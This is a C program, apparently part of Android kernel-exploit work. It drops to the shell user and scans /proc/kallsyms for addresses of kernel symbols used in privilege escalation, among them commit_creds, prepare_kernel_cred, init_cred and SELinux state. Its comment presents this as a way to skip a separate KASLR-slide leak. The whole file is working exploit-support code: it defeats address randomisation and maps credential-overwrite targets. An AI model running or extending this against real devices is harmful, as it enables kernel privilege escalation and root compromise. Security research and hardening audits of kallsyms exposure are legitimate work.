/* Confirm what an unprivileged process can read out of /proc/kallsyms.
 *
 * If kptr_restrict is 0 this yields the real text base and every symbol, which
 * removes the need for a separate KASLR-slide leak entirely.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

static const char *want[] = {
    "_text", "init_cred", "init_task", "commit_creds", "prepare_kernel_cred",
    "rt_sched_class", "policydb", "selinux_enabled", "sysctl_bootid",
    "rt_mutex_adjust_prio_chain", "remove_waiter", "ashmem_fops",
    NULL
};

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setgid(2000) || setuid(2000))
        printf("[ky] drop failed: %s\n", strerror(errno));
    printf("[ky] uid=%d\n", getuid());

    int fd = open("/proc/kallsyms", O_RDONLY);
    if (fd < 0) { printf("[ky] open failed: %s\n", strerror(errno)); return 1; }

    char line[512];
    int found = 0, total = 0;
    size_t len = 0;
    while ((len = 0), 1) {
        /* read one line at a time */
        char c;
        ssize_t r;
        while ((r = read(fd, &c, 1)) == 1 && c != '\n' && len < sizeof line - 1)
            line[len++] = c;
        line[len] = 0;
        if (len == 0 && r <= 0) break;
        total++;
        for (int i = 0; want[i]; i++) {
            /* lines look like:  ffffff89... T symbol */
            char *sp = strchr(line, ' ');
            if (!sp) continue;
            char *nm = sp + 1;
            while (*nm == ' ') nm++;
            nm++;                     /* skip the type letter */
            while (*nm == ' ') nm++;
            if (strcmp(nm, want[i]) == 0) {
                printf("[ky] %-28s %s\n", want[i], line);
                found++;
            }
        }
    }
    close(fd);
    printf("[ky] scanned %d symbols, matched %d\n", total, found);
    return 0;
}
